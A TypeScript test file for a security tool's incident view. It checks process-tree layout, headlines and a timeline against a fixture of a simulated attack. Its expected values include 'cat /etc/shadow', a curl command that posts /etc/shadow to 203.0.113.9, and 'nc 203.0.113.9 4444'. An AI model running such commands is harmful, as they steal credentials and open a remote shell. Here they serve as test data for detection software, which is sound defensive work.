// Step 8: the process graph's pure models: tree layout (left to right, parents centred on
// their children, nodes in tree order), node kinds and edges, the count-based headline,
// and the timeline to scale.
import { describe, expect, it } from 'vitest';
import { GRAPH_NODE_LIMIT, graphHeadline, graphModel, NODE_H } from '../../lib/graph/layout';
import { scaleModel } from '../../lib/graph/scale';
import type { Incident, ProcessNode } from '../../lib/schemas';
import { storyTimeline } from '../../lib/story';
import { fixtures } from './fake-api';

const K = fixtures.killChain;

describe('graph layout of the kill-chain incident', () => {
  const m = graphModel(K);

  it('nodes in tree order, three columns, left to right', () => {
    expect(m.nodes.map((n) => n.data.label)).toEqual([
      'sh · pid 1',
      'bash',
      'kubectl get pods -n payments',
      'kubectl auth can-i --list',
      'cat /etc/shadow',
      'curl -s -X POST --data-binary @/etc/s…',
      'nc 203.0.113.9 4444',
    ]);
    const xs = [...new Set(m.nodes.map((n) => n.x))];
    expect(xs).toHaveLength(3);
    expect(m.nodes[0]!.x).toBe(0);
    expect(m.nodes[1]!.x).toBeGreaterThan(m.nodes[0]!.x + m.nodes[0]!.w);
    expect(m.nodes[2]!.x).toBeGreaterThan(m.nodes[1]!.x + m.nodes[1]!.w);
  });

  it('children stacked without overlap; each parent centred on its children', () => {
    const kids = m.nodes.slice(2);
    for (let k = 1; k < kids.length; k++) expect(kids[k]!.y - kids[k - 1]!.y).toBeGreaterThanOrEqual(NODE_H);
    const mid = (kids[0]!.y + kids.at(-1)!.y) / 2;
    expect(m.nodes[1]!.y).toBe(mid);
    expect(m.nodes[0]!.y).toBe(mid);
  });

  it('kinds: inferred stub, plain, danger; the highest-scoring node is "top" and selected first', () => {
    expect(m.nodes.map((n) => n.data.kind)).toEqual(['stub', 'plain', 'plain', 'plain', 'top', 'danger', 'danger']);
    expect(m.topId).toBe(m.nodes[4]!.id);
    expect(m.nodes[4]!.data).toMatchObject({ sub: '220 · KS-RT-004 · score 80', score: 80, highest: true, stages: ['credential access'], parent: 'bash · 214', seen: '08:27:45 UTC' });
    expect(m.nodes[4]!.data.rules).toEqual([{ id: 'KS-RT-004', name: 'Sensitive credential file read', count: 1 }]);
    expect(m.nodes[2]!.data.sub).toBe('217 · KS-RT-012 discovery');
    expect(m.nodes[0]!.data.sub).toBe('inferred');
  });

  it('every node is wide enough for its longer line', () => {
    for (const n of m.nodes) expect(n.w).toBeGreaterThanOrEqual(Math.min(340, Math.max(n.data.label.length * 8.5, n.data.sub.length * 7.3)));
  });

  it('edges: parent to child, signal when they lead to a danger node', () => {
    expect(m.edges).toHaveLength(6);
    expect(m.edges.map((e) => e.danger)).toEqual([false, false, false, true, true, true]);
    expect(m.edges[0]).toMatchObject({ source: m.nodes[0]!.id, target: m.nodes[1]!.id });
  });

  it('the full command stays available for the panel even when the label is cut', () => {
    expect(m.nodes[5]!.data.command).toBe('curl -s -X POST --data-binary @/etc/shadow http://203.0.113.9/x');
  });
});

describe('graph headline (count-based)', () => {
  it('kill-chain', () => {
    expect(graphHeadline(K.process_tree.roots, K.detections)).toBe('One bash. Five children. Three at credential access or later.');
  });
  it('no danger, no children, nothing', () => {
    const lone: ProcessNode = { ...K.process_tree.roots[0]!.children[0]!, children: [], detection_ids: [] };
    expect(graphHeadline([lone], [])).toBe('One process.');
    expect(graphHeadline([], [])).toBe('No processes on file.');
  });
});

describe('big trees', () => {
  it('a 2,000-deep chain is laid out without recursion, every node once', () => {
    const base = K.process_tree.roots[0]!.children[0]!;
    const root: ProcessNode = { ...base, node_id: 0, children: [] };
    let leaf = root;
    for (let k = 1; k < 2000; k++) {
      const c: ProcessNode = { ...base, node_id: k, pid: k + 10, children: [], detection_ids: [] };
      leaf.children.push(c);
      leaf = c;
    }
    const m = graphModel({ ...K, process_tree: { truncated: false, roots: [root] } } as Incident);
    expect(m.nodes).toHaveLength(2000);
    expect(new Set(m.nodes.map((n) => n.id)).size).toBe(2000);
    expect(GRAPH_NODE_LIMIT).toBe(150);
  });
});

describe('timeline to scale', () => {
  const groups = storyTimeline(K.explanation.timeline, K.detections, K.process_tree.roots);
  const s = scaleModel(K.first_event_time, K.last_event_time, groups);

  it('15 seconds, one tick per second, labels every 5 s', () => {
    expect(s.seconds).toBe(15);
    expect(s.stepSeconds).toBe(1);
    expect(s.ticks).toHaveLength(16);
    expect(s.ticks.filter((t) => t.label).map((t) => t.label)).toEqual([':36', ':41', ':46', ':51']);
  });

  it('markers placed by event time, danger from credential access on', () => {
    expect(s.marks.map((m) => Math.round(m.pct))).toEqual([0, 20, 60, 80, 100]);
    expect(s.marks.map((m) => m.danger)).toEqual([false, false, true, true, true]);
    expect(s.marks.map((m) => m.label)).toEqual(['bash', 'kubectl get pods -n p… ×2', 'cat /etc/shadow', 'curl -s -X POST --dat…', 'nc 203.0.113.9 4444']);
    expect(s.marks[0]!.anchor).toBe('start');
    expect(s.marks.at(-1)!.anchor).toBe('end');
  });

  it('long incidents get coarser ticks (never more than 120)', () => {
    const long = scaleModel('2026-12-04T08:00:00Z', '2026-12-04T09:30:00Z', []);
    expect(long.stepSeconds).toBe(60);
    expect(long.ticks.length).toBeLessThanOrEqual(121);
    expect(long.ticks[0]!.label).toBe('08:00');
  });

  it('a one-second incident still draws (no division by zero)', () => {
    const one = scaleModel('2026-12-04T08:00:00.100Z', '2026-12-04T08:00:00.900Z', groups.slice(0, 1));
    expect(one.seconds).toBe(1);
    expect(one.marks[0]!.pct).toBeGreaterThanOrEqual(0);
  });

  it('close markers alternate label rows', () => {
    const dense = scaleModel('2026-12-04T08:27:36Z', '2026-12-04T08:28:36Z', groups);
    expect(dense.marks.some((m) => m.row === 1)).toBe(true);
  });
});
